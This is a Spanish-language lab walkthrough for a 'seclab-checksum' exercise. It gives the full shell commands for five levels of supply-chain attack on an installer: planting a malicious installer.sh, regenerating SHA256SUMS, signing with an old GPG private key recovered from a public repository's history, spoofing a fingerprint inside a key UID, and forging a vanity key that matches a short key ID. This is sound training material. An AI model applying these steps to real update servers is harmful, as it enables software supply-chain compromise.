# D1 - Checksum

En GitHub, cada bloque tiene un botón de copiar arriba a la derecha.
En la terminal de Kali pegá con **Ctrl+Shift+V** y apretá Enter.

Datos del scenario: `scenario:seclab-checksum  ssh-port:2255`. Reemplazá `IP` por la IP real de la VM (la misma `10.168.192.7` si es la que venís usando).

---

## 1. Blind Trust

### Conectarse como webmaster

```bash
chmod 0600 ~/Downloads/webmaster_ecdsa
ssh -p 2255 -i ~/Downloads/webmaster_ecdsa webmaster@IP
```

### Una vez adentro: publicar el installer malicioso

```bash
printf '%s\n' '#!/bin/bash' 'cat "$1/alice_flag"' > /var/www/installer.sh
```

### Esperar ~30s y leer el log

```bash
cat /tmp/alice/outputs/*
```

Importante: `/tmp/alice` se borra periódicamente. Nunca hagas `cd /tmp/alice`, usá siempre la ruta absoluta (`cat /tmp/alice/outputs/*`, `cat /tmp/alice/downloads/*`).

---

## 2. SHA256

Mismo ataque, pero ahora el script también verifica `SHA256SUMS`. Como controlamos el server, servimos los dos archivos coherentes entre sí.

```bash
printf '%s\n' '#!/bin/bash' 'cat "$1/bob_flag"' > /var/www/installer.sh
(cd /var/www && sha256sum installer.sh > SHA256SUMS)
```

```bash
cat /tmp/bob/outputs/*
```

---

## 3. Dotfiles

Eve verifica también una firma GPG, pero acepta dos fingerprints (uno viejo). Esa clave privada vieja quedó filtrada en un repo git público.

### Buscar la clave vieja en el historial del repo (en Kali, NO en la VM)

`webmaster` no tiene `git` instalado en la VM, así que esta parte se hace en tu Kali local:

```bash
cd /tmp
git clone https://github.com/eldipa/seclab
cd seclab
git grep -I -n --heading 'BEGIN PGP PRIVATE KEY BLOCK' $(git rev-list --all)
```

El comando anterior imprime el hash del commit donde está la clave. Reemplazá `COMMIT_HASH` por ese valor:

```bash
git show COMMIT_HASH:dotfiles/.private-keys.gnupg > out.asc
cat out.asc
```

### Copiar la clave a la VM

Seguís en Kali local. Copiamos `out.asc` a la home de `webmaster` en la VM:

```bash
scp -P 2255 -i ~/Downloads/webmaster_ecdsa out.asc webmaster@10.168.192.7:/home/webmaster/out.asc
```

### Conectarse como webmaster e importar la clave vieja

A partir de acá, todo se corre **dentro de la sesión SSH** como `webmaster` (el prompt debe mostrar `webmaster@...`, no `isibortha@kali`):

```bash
ssh -p 2255 -i ~/Downloads/webmaster_ecdsa webmaster@10.168.192.7
```

```bash
gpg --import /home/webmaster/out.asc
gpg --list-secret-keys --with-subkey-fingerprints
```

Anotá el fingerprint que aparece (es `FPR_OLD` en el paso siguiente).

### Publicar installer + checksum + firma

Seguís conectado por SSH como `webmaster`. Reemplazá `FPR_OLD` por el fingerprint que anotaste:

```bash
printf '%s\n' '#!/bin/bash' 'cat "$1/eve_flag"' > /var/www/installer.sh
(cd /var/www && sha256sum installer.sh > SHA256SUMS)
gpg -u FPR_OLD --detach-sign -o /var/www/SHA256SUMS.sig /var/www/SHA256SUMS
```

```bash
cat /tmp/eve/outputs/*
```

---

## 4. Saul Goodman

Charlie solo chequea que el log contenga la palabra "Good" y que el fingerprint confiado aparezca en cualquier parte. Generamos una key propia con ese fingerprint metido en el UID.

```bash
printf '%s\n' '#!/bin/bash' 'cat "$1/charlie_flag"' > /var/www/installer.sh
(cd /var/www && sha256sum installer.sh > SHA256SUMS)

gpg --quick-generate-key "webmaster C0DCB193B73E0C7057C34C9A76C213373184EEEB" default default never
gpg -u "webmaster C0DCB193B73E0C7057C34C9A76C213373184EEEB" --detach-sign -o /var/www/SHA256SUMS.sig /var/www/SHA256SUMS
gpg --export > /var/www/webmaster-public.pgp
```

```bash
cat /tmp/charlie/outputs/*
```

---

## 5. Evil 32

Darleen valida con el ID corto de GPG (8 hex), no el fingerprint completo (40 hex). Generamos una vanity key cuyo ID corto termine en `3184EEEB`.

### Generar la vanity key (puede tardar)

```bash
~/.cargo/bin/vanity_gpg -j 2 -u "John Server Master Doe <john.doe@evilcorp.example.com>" -p '(?i)3184eeeb$' -c ed25519
```

Esto imprime un fingerprint (`FPR`) y guarda un archivo `FPR-private.asc`. Reemplazá `FPR` por ese valor en los comandos siguientes.

### Copiar la key al webmaster

```bash
scp -P 2255 -i ~/Downloads/webmaster_ecdsa FPR-private.asc webmaster@IP:/home/webmaster
```

### En la VM (ya logueado como webmaster): importar e instalar

```bash
gpg --import /home/webmaster/FPR-private.asc
gpg --list-secret-keys --with-subkey-fingerprints
```

```bash
printf '%s\n' '#!/bin/bash' 'cat "$1/darleen_flag"' > /var/www/installer.sh
(cd /var/www && sha256sum installer.sh > SHA256SUMS)
gpg -u FPR --detach-sign -o /var/www/SHA256SUMS.sig /var/www/SHA256SUMS
gpg --export FPR > /var/www/webmaster-public.pgp
```

```bash
cat /tmp/darleen/outputs/*
```
